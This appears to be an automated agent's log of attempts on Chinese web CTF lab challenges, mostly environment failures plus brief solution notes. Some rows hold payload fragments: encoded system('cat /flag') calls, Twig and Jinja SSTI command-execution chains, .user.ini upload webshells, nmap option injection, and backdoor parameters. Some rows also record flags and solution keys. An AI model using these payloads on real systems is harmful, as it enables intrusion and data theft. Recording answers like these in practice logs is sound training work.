WEB | [HCTF 2018]admin · WEB | Unicode碰撞admın注册登录 库精确命中但卡Hello admın未规范化 | 库精确命中但卡Hello admın未规范化
WEB | [强网杯 2019]高明的黑客 · WEB | 强网杯2019高明的黑客,www.tar.gz含3001个混淆php后门 库无解法需批量爆破参数 | 库无解法需批量爆破参数
WEB | [NewStarCTF 2023 公开赛道]ez_sql · WEB | 字符型SQL注入,关键字大小写绕过,WEB 库无解法(WebSearch得WP:5列,ctf库,here_is_flag表) | 库无解法(WebSearch得WP:5列,ctf库,here_is_flag表)
WEB | [极客大挑战 2019]Http · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [HCTF 2018]admin · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [强网杯 2019]高明的黑客 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [极客大挑战 2019]FinalSQL · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [De1CTF 2019]SSRF Me · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]Unserialize？ · W | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]我真的会谢 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [MRCTF2020]Ezpop · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [SUCTF 2019]CheckIn · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [VNCTF2021]Ez_game · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [网鼎杯 2020 朱雀组]phpweb · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [Dest0g3 520迎新赛]SimpleRCE · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [BJDCTF2020]Mark loves cat · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [FBCTF2019]RCEService · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [RoarCTF 2019]Easy Calc · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]multiSQL · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [Dest0g3 520迎新赛]EasySSTI · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]BabySSTI_One · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [HFCTF2020]EasyLogin · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [2022DASCTF MAY 出题人挑战赛]Power Cookie ·  | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]BabySSTI_Two · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]So Baby RCE · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]游戏高手 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [BJDCTF2020]Cookie is so stable · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [CSCCTF 2019 Qual]FlaskLight · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [DASCTF 2024最后一战｜寒夜破晓，冬至终章]const_pytho | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [RCTF 2019]Nextphp · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [CISCN 2019 初赛]Love Math · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [HarekazeCTF2019]Avatar Uploader 1 · W | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]Upload again! ·  | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [CISCN2019 华北赛区 Day1 Web2]ikun · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [MRCTF2020]PYWebsite · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [网鼎杯 2018]Comment · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [GWCTF 2019]我有一个数据库 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [HFCTF2021 Quals]Unsetme · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [网鼎杯2018]Unfinish · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [强网杯 2019]Upload · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [MRCTF2020]套娃 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]medium_sql · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [BJDCTF2020]The mystery of ip · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [SCTF2019]Flag Shop · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [SWPUCTF 2018]SimplePHP · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [WUSTCTF2020]朴实无华 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]POP Gadget · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [GYCTF2020]FlaskApp · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]R!C!E! · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]HTTP · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [Dest0g3 520迎新赛]funny_upload · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]BabySSTI_Three · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [34C3CTF 2017]urlstorage · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 2023 公开赛道]Include 🍐 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [GXYCTF2019]StrongestMind · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [pasecactf_2019]flask_ssti · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]ezAPI · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]NotPHP · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [CISCN2019 华北赛区 Day1 Web1]Dropbox · WE | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]Word-For-You(2 Gen)  | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [WUSTCTF2020]颜值成绩查询 · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [护网杯 2018]easy_laravel · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [NewStarCTF 公开赛赛道]又一个SQL · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [RCTF2015]EasySQL · WEB | 靶机题env=1需start 平台槽位active_count=1/limit=1被占,start报ERR409 | 平台槽位active_count=1/limit=1被占,start报ERR409
WEB | [极客大挑战 2019]Http · WEB | Secret.php三段绕过:Referer=Sycsecret.buuoj.cn→UA=Syclover→XFF本地 openresty realip覆盖XFF,127.0.0.1/localhost/多IP头全被拦在 | openresty realip覆盖XFF,127.0.0.1/localhost/多IP头全被拦在local
WEB | [HCTF 2018]admin · WEB | HCTF2018 admin Flask session伪造经典题,启动需60秒 需泄露secret_key伪造admin session,时间不够启动+伪造 | 需泄露secret_key伪造admin session,时间不够启动+伪造
WEB | [强网杯 2019]高明的黑客 · WEB | 强网杯2019高明的黑客,源码审计找webshell后门参数 需启动靶机+批量GET爆破PHP后门,时间不够 | 需启动靶机+批量GET爆破PHP后门,时间不够
WEB | [极客大挑战 2019]Http · WEB | Web三层header:Referer=Sycsecret.buuoj.cn+UA=Syclover过前两关,Secret.php触发onl 试XFF/X-Real-IP/Client-IP/X-Originating- | 试XFF/X-Real-IP/Client-IP/X-Originating-IP/Forwarded全被openresty网关覆盖仍No!!
WEB | [极客大挑战 2019]Http · WEB | 读库命中10次:Secret.php三层header,Referer=Sycsecret.buuoj.cn+UA=Syclover过前两层, 实测XFF/X-Real-IP/Client-IP/CF/Forwarded/ | 实测XFF/X-Real-IP/Client-IP/CF/Forwarded/IPv6/chain全被平台openresty realip覆盖,源码路
WEB | [HCTF 2018]admin · WEB | 读库命中多次:HCTF2018 admin,Unicode碰撞admın(U+0131)注册登录或Flask session伪造需secre 库卡点:服务器未折叠U+0131首页仍Hello admın无flag,改密码 | 库卡点:服务器未折叠U+0131首页仍Hello admın无flag,改密码只改admın自身
WEB | [强网杯 2019]高明的黑客 · WEB | 读库命中:强网杯2019高明的黑客,www.tar.gz含3001个混淆php后门需下载全站批量爆破可用文件+参数 库无解法,平台槽位偶发409,靶机启动+批量爆破超单题4分钟预算 | 库无解法,平台槽位偶发409,靶机启动+批量爆破超单题4分钟预算
WEB | [极客大挑战 2019]FinalSQL · WEB | 读库命中:极客大挑战FinalSQL search.php?id盲注,真=NO!Not this/假=ERROR!!!,WAF拦and/or start报ERR409平台槽位active_count=1/limit=1被 | start报ERR409平台槽位active_count=1/limit=1被前题靶机占用
WEB | [De1CTF 2019]SSRF Me · WEB | 读库命中:De1CTF SSRF Me源码在GitHub,靶机env=1 平台槽位active_count=1/limit=1被前题靶机占用,start必报ERR409 | 平台槽位active_count=1/limit=1被前题靶机占用,start必报ERR409
WEB | [极客大挑战 2019]Http · WEB | Secret.php链:Referer=Sycsecret.buuoj.cn+UA=Syclover过前两关 第三关only-read-locally:openresty网关覆盖XFF/X-Real-IP/Cl | 第三关only-read-locally:openresty网关覆盖XFF/X-Real-IP/Client-IP全无效
WEB | [HCTF 2018]admin · WEB | HCTF2018 admin Unicode碰撞+session伪造 admın服务器不折叠(Hello admın),ᴬdmin→NFKC成Admin非admin | admın服务器不折叠(Hello admın),ᴬdmin→NFKC成Admin非admin
WEB | [强网杯 2019]高明的黑客 · WEB | www.tar.gz含3001混淆php wp给出唯一可用后门xk0SzyKwfzw.php参数Efa5BVG执行cat /flag | wp给出唯一可用后门xk0SzyKwfzw.php参数Efa5BVG执行cat /flag
WEB | [极客大挑战 2019]FinalSQL · WEB | FinalSQL异或盲注0^(条件)真=NO!Not this假=ERROR 库卡点select(flag)from(flag)错,正确F1naI1y表password字段 | 库卡点select(flag)from(flag)错,正确F1naI1y表password字段
WEB | [De1CTF 2019]SSRF Me · WEB | De1CTF SSRF Me源码GitHub,md5(secret+param+action) hashpumpy装不上改手写MD5长度扩展,keylen=16+len(param) | hashpumpy装不上改手写MD5长度扩展,keylen=16+len(param)
WEB | [RoarCTF 2019]Easy Calc · WEB | Easy Calc源码eval echo+黑名单拦空格引号$ %20num=绕过外部openresty WAF | %20num=绕过外部openresty WAF
WEB | [NewStarCTF 2023 公开赛道]Unserialize？ · W | NewStarCTF反序列化evil类__destruct system ban cat/tac/more/tail/base public属性cmd序列化长度需精确(私有\0evil\0cmd是9) | public属性cmd序列化长度需精确(私有\0evil\0cmd是9)
WEB | [MRCTF2020]Ezpop · WEB | MRCTF Ezpop POP链Show->Test->Modifier->include Show.source引用自身r:1触发__toString,php://filter读flag.p | Show.source引用自身r:1触发__toString,php://filter读flag.php
WEB | [NewStarCTF 公开赛赛道]我真的会谢 · WEB | 我真的会谢三部分flag .index.php.swp(vim交换文件)含PartTwo,www.zip的secret含Par | .index.php.swp(vim交换文件)含PartTwo,www.zip的secret含PartThree,robots.txt/wp给Part
WEB | [SUCTF 2019]CheckIn · WEB | SUCTF CheckIn上传拦<? GIF89a头过exif图片检查,.user.ini设auto_prepend_file=shell | GIF89a头过exif图片检查,.user.ini设auto_prepend_file=shell.gif触发
WEB | [VNCTF2021]Ez_game · WEB | VNCTF Ez_game前端游戏 grep长字符串找到混淆代码里的yWin! flag{this_game_is_funny!} | grep长字符串找到混淆代码里的yWin! flag{this_game_is_funny!}
WEB | [极客大挑战 2019]Http · WEB | 库精确命中三层header链:Referer+UA+XFF 前两层过,第三层only-read-locally | 前两层过,第三层only-read-locally
WEB | [极客大挑战 2019]Http · WEB | Referer+UA两header已过,第三层only-read-locally XFF全变体被平台openresty网关覆盖非题目问题 | XFF全变体被平台openresty网关覆盖非题目问题
WEB | [HCTF 2018]admin · WEB | 验证码从Flask session的base64解出,注册ᴬdmin/admın/ⓐdmin成功 登录均显示you are not admin,未触发权限 | 登录均显示you are not admin,未触发权限
WEB | [极客大挑战 2019]Http · WEB | start报ERR409环境槽位满(active1/limit1被PWN靶机占) 按铁律ERR不重试直接跳;此题第三关locally访问openresty覆盖XFF套路库5条全卡死 | 按铁律ERR不重试直接跳;此题第三关locally访问openresty覆盖XFF套路库5条全卡死
WEB | [HCTF 2018]admin · WEB | Unicode欺骗ᴬdmin(U+1D2C)注册→nodeprep变Admin,change页strlower二次变admin改其密码 session里image字段base64即验证码;change表单字段是newpa | session里image字段base64即验证码;change表单字段是newpassword
WEB | [网鼎杯 2020 朱雀组]phpweb · WEB | index.php的func参数有disable_fun黑名单 highlight_file读源码见Test类__destruct,unserialize未禁,构造 | highlight_file读源码见Test类__destruct,unserialize未禁,构造序列化触发system读flag
WEB | [极客大挑战 2019]Http · WEB | 三层HTTP头校验Referer+UA已过,第三关only-read-locally需本地IP 缺环境:平台openresty网关覆盖XFF等所有来源头,试遍XFF/X-Real-IP/Clien | 缺环境:平台openresty网关覆盖XFF等所有来源头,试遍XFF/X-Real-IP/Client-IP/Forwarded均无效
WEB | [BJDCTF2020]Mark loves cat · WEB | WEB变量覆盖12808x=12808y,三种payload ?yds=flag使=() | ?yds=flag使=()
WEB | [Dest0g3 520迎新赛]SimpleRCE · WEB | WEB eval+超长黑名单str_ireplace,含system/cat/flag但漏hex2bin POST aaa=hex2bin('73797374656d')(hex2bin('63617420 | POST aaa=hex2bin('73797374656d')(hex2bin('636174202f666c6167'))读/flag
WEB | [FBCTF2019]RCEService · WEB | WEB RCEService需JSON cmd+preg_match检测,试%0a换行/直接命令均Hacking 缺思路:时间不足未拿到正确绕过payload,未深挖json数组/变量覆盖等变体 | 缺思路:时间不足未拿到正确绕过payload,未深挖json数组/变量覆盖等变体
WEB | [极客大挑战 2019]Http · WEB | 缺环境:start报ERR409靶机槽位active1/limit1被XSS环境占用 读库三次记录第三关only-read-locally需tcp直通,XFF被网关覆盖 | 读库三次记录第三关only-read-locally需tcp直通,XFF被网关覆盖
WEB | [Dest0g3 520迎新赛]EasySSTI · WEB | 缺环境:start报ERR409靶机槽位active1/limit1被XSS占用 读库SSTI套路齐但无法拿到靶机URL | 读库SSTI套路齐但无法拿到靶机URL
WEB | [NewStarCTF 公开赛赛道]So Baby RCE · WEB | 缺思路:PHP system(cmd)过滤/和fl等,ls/export/pwd可用 当前目录仅index.php,构造根路径/PWD:0:1未读到flag | 当前目录仅index.php,构造根路径/PWD:0:1未读到flag
WEB | [BJDCTF2020]Cookie is so stable · WEB | 缺时间:Flask签名session题,cookie session=eyJpbWFnZSI..含image字段base64 剩2分钟不足以伪造session/解密钥 | 剩2分钟不足以伪造session/解密钥
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 缺时间:index.php.bak为PHPJiaMi加密源码,解密+审上传逻辑超预算 题面要求讲清解密原理 | 题面要求讲清解密原理
WEB | [极客大挑战 2019]Http · WEB | 三层header校验:Referer Sycsecret.buuoj.cn+UA Syclover已过 第三层only-read-locally需伪造来源IP但openresty覆盖XFF全无效 | 第三层only-read-locally需伪造来源IP但openresty覆盖XFF全无效
WEB | [Dest0g3 520迎新赛]EasySSTI · WEB | username={{7*7}}回显49确认SSTI 黑list含_/空格/引号/class/globals/builtins/read,用{%set换行 | 黑list含_/空格/引号/class/globals/builtins/read,用{%set换行}下划线由(()
WEB | [NewStarCTF 公开赛赛道]So Baby RCE · WEB | cmd参数system,黑名单cat/fl/空格/斜杠/&& （未记录） | （未记录）
WEB | [BJDCTF2020]Cookie is so stable · WEB | flag.php的username POST后写入user cookie,Twig渲染({{7*7}}回显49) POST Twig payload registerUndefinedFilterCallback( | POST Twig payload registerUndefinedFilterCallback(exec)+getFilter(cat /flag
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 文件上传题index.php.bak是PHPJiaMi加密,需解密审上传逻辑 上传jpg返回upload/随机名.jpg,upfile字段指定php名失败 | 上传jpg返回upload/随机名.jpg,upfile字段指定php名失败
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | nmap扫描表单host参数,注释flag in /flag 试-iL /flag及命令注入均被过滤(Host maybe down/Something went | 试-iL /flag及命令注入均被过滤(Host maybe down/Something went wrong)
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | include(seed.php)后mt_srand固定种子,Hint给mt_rand()需POST guess匹配md5(mt_rand( flag在flag.php | flag在flag.php
WEB | [CSCCTF 2019 Qual]FlaskLight · WEB | search参数SSTI,{{7*7}}回显49 试lipsum.__globals__['os'].popen读flag返回空结果,命令回显为空疑似 | 试lipsum.__globals__['os'].popen读flag返回空结果,命令回显为空疑似受限
WEB | [极客大挑战 2019]Http · WEB | 三层header:Referer Sycsecret+UA Syclover已过,Secret.php卡only local XFF/X-Real-IP/Client-IP全变体试过 | XFF/X-Real-IP/Client-IP全变体试过
WEB | 傻fufu的工作日 · WEB | 文件上传md5命名,index.php.bak泄露PHPJiaMi加密源码 需解密PHPJiaMi混淆源码审上传逻辑 | 需解密PHPJiaMi混淆源码审上传逻辑
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | Nmap扫描页host参数命令注入,;cat/flag返回Host maybe down 写web目录文件404,输出未回显 | 写web目录文件404,输出未回显
WEB | IncludeOne · WEB | 文件包含+mt_srand种子爆破,源码公开Hint给首个mt_rand 需php_mt_seed反推种子算第二个随机数POST guess | 需php_mt_seed反推种子算第二个随机数POST guess
WEB | [CSCCTF 2019 Qual]FlaskLight · WEB | Flask SSTI search参数{{7*7}}=49 warning子类popen命令执行,find定位/flasklight/coomme_geeeet | warning子类popen命令执行,find定位/flasklight/coomme_geeeett_youur_flek读flag
WEB | Upload again! · WEB | 文件上传题,剩余时间不足 未启动靶机深入 | 未启动靶机深入
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战Http,路径Secret.php大写S,Referer=Sycsecret.buuoj.cn+UA=Syclover过前两层 第三层only-read-locally检查REMOTE_ADDR,openres | 第三层only-read-locally检查REMOTE_ADDR,openresty网关覆盖XFF各种变体均blocked
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 文件上传题index.php.bak是PHPJiaMi加密,upfile字段+文件双字段 上传jpg成功返回upload/md5.jpg但静态不执行PHP,.htaccess/pHp/%00 | 上传jpg成功返回upload/md5.jpg但静态不执行PHP,.htaccess/pHp/%00全被拦
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | Nmap扫描题host参数可注入nmap选项,-oG -生效返回扫描结果 报错泄露后端simplexml读xml/<md5>.xml,-iL /flag致nmap解析flag | 报错泄露后端simplexml读xml/<md5>.xml,-iL /flag致nmap解析flag超时,-oX写路径被host校验拦
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | 文件包含+mt_srand,源码公开Hint首个mt_rand=1219893521,需php_mt_seed反推种子算第二随机数POST 无php/php_mt_seed,C暴力30亿种子未命中(可能seed更大或PH | 无php/php_mt_seed,C暴力30亿种子未命中(可能seed更大或PHP MT实现差异)
WEB | [极客大挑战 2019]Http · WEB | Referer+UA过前两层,第三层only-read-locally 新发现robots.txt泄露/static/secretkey.txt=you-will-neve | 新发现robots.txt泄露/static/secretkey.txt=you-will-never-guess但各种header/cookie/参
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 文件上传题index.php.bak是PHPJiaMi加密3个eval 装php8但源码PHP5花括号语法,配对替换后语法过但print无输出 | 装php8但源码PHP5花括号语法,配对替换后语法过但print无输出
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | host参数传入nmap,-oG可写结果文件但分号/管道被过滤 result.php?f=限5位hex白名单路径穿越无效 | result.php?f=限5位hex白名单路径穿越无效
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | include固定种子mt_rand,hint=1219893521 php_mt_seed反推seed=1145146算出第2个mt_rand=1202031004 | php_mt_seed反推seed=1145146算出第2个mt_rand=1202031004
WEB | [极客大挑战 2019]Http · WEB | 靶机HTTP可达Secret.php三层header:Referer=Sycsecret.buuoj.cn+UA=Syclover已过 第三层only-read-locally卡住,XFF/X-Real-IP/Clien | 第三层only-read-locally卡住,XFF/X-Real-IP/Client-IP全试无效
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 库2条失败记录均槽位满,本轮已掌握删旧环境释放槽位法 但题为上传+index.php.bak的PHPJiaMi加密解密+.htaccess绕过多步链 | 但题为上传+index.php.bak的PHPJiaMi加密解密+.htaccess绕过多步链
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | 靶机Nmap可达(2b76...80),表单POST host参数 命令注入 | 命令注入
WEB | [极客大挑战 2019]Http · WEB | 三层header:Referer Sycsecret+UA Syclover已过,第三层only-read-locally卡住 XFF/X-Real-IP/Client-IP等全变体+特殊格式均被openresty网关覆 | XFF/X-Real-IP/Client-IP等全变体+特殊格式均被openresty网关覆盖
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 文件上传题index.php.bak为PHPJiaMi加密源码 上传jpg返回upload/md5.jpg静态目录不执行PHP,.htaccess/pHp/%00全 | 上传jpg返回upload/md5.jpg静态目录不执行PHP,.htaccess/pHp/%00全被拦
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | Nmap扫描框host参数可注入nmap选项,结果存xml/<md5>.xml后端simplexml解析 baseline -oG回显正常,-iL /flag致nmap解析超时结果文件不生成 | baseline -oG回显正常,-iL /flag致nmap解析超时结果文件不生成
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | include(seed.php)固定种子Hint=1219893521,php_mt_seed得种子1145146算第二次mt_rand= 需file含NewStar且不含base/..,flag.php%00NewS | 需file含NewStar且不含base/..,flag.php%00NewStar与php://filter均include成功但无输出
WEB | [极客大挑战 2019]Http · WEB | 三层header题:Referer=Sycsecret.buuoj.cn过L1,UA=Syclover过L2到only-read-local 第三层需XFF127.0.0.1但openresty网关覆盖,10种IP头全试 | 第三层需XFF127.0.0.1但openresty网关覆盖,10种IP头全试无效
WEB | [PWNHUB 公开赛 2018]傻 fufu 的工作日 · WEB | 文件上传md5命名,index.php.bak是PHPJiaMi加密源码,容器php:5.6-cli可用 eval->echo替换后因乱码中文变量名在CLI locale下Undefined variabl | eval->echo替换后因乱码中文变量名在CLI locale下Undefined variable解码失败,需专用解密工具
WEB | [网鼎杯 2020 朱雀组]Nmap · WEB | Nmap扫描host参数可注入nmap选项,flag在/flag,结果存xml/<5位hex>.xml由simplexml解析 baseline -oG回显正常,-iL/flag配合-sn/-sL/-Pn/-vvv均Ho | baseline -oG回显正常,-iL/flag配合-sn/-sL/-Pn/-vvv均Host maybe down无回显
WEB | [NewStarCTF 公开赛赛道]IncludeOne · WEB | include(seed.php)固定种子mt_rand,Hint=1219893521,PHP8.3 mt_srand(1145146)首 库给seed1145146,本地PHP8算次值1202031004 POST  | 库给seed1145146,本地PHP8算次值1202031004 POST guess过
WEB | [NewStarCTF 2023 公开赛道]Upload again! ·  | text upload:前端validateForm未定义可curl绕过;后端两层:非图片后缀"打不开",含< | upload:前端validateForm未定义可curl绕过;后端两层:非图片后缀"打不开",含<?提示"php";GIF头+<script lan
WEB | [MRCTF2020]PYWebsite · WEB | signal PYWebsite:首页flag.php提示验证在后端仅购买者和我能看,已保存购买者IP;前端MD5 | PYWebsite:首页flag.php提示验证在后端仅购买者和我能看,已保存购买者IP;前端MD5授权码0cd4da0223c0b280829dc3
WEB | [CISCN 2019 初赛]Love Math · WEB | signal Love Math:源码show_source给出,黑名单空格引号反引号[]但无$/;,白名单数学函 | Love Math:源码show_source给出,黑名单空格引号反引号[]但无$/;,白名单数学函数含base_convert/dechex,eva
WEB | [RCTF 2019]Nextphp · WEB | signal Nextphp:eval($_GET[a]) PHP7.4-dev FFI enabled但disa | Nextphp:eval($_GET[a]) PHP7.4-dev FFI enabled但disable_functions禁system/exec
WEB | [极客大挑战 2019]Http · WEB | 极客大挑战2019 Http,WEB靶机题(Referer/UA/local+XFF三关) start报ERR409环境槽位满(active1/limit1被PWN靶机占),按铁律ERR不重试 | start报ERR409环境槽位满(active1/limit1被PWN靶机占),按铁律ERR不重试
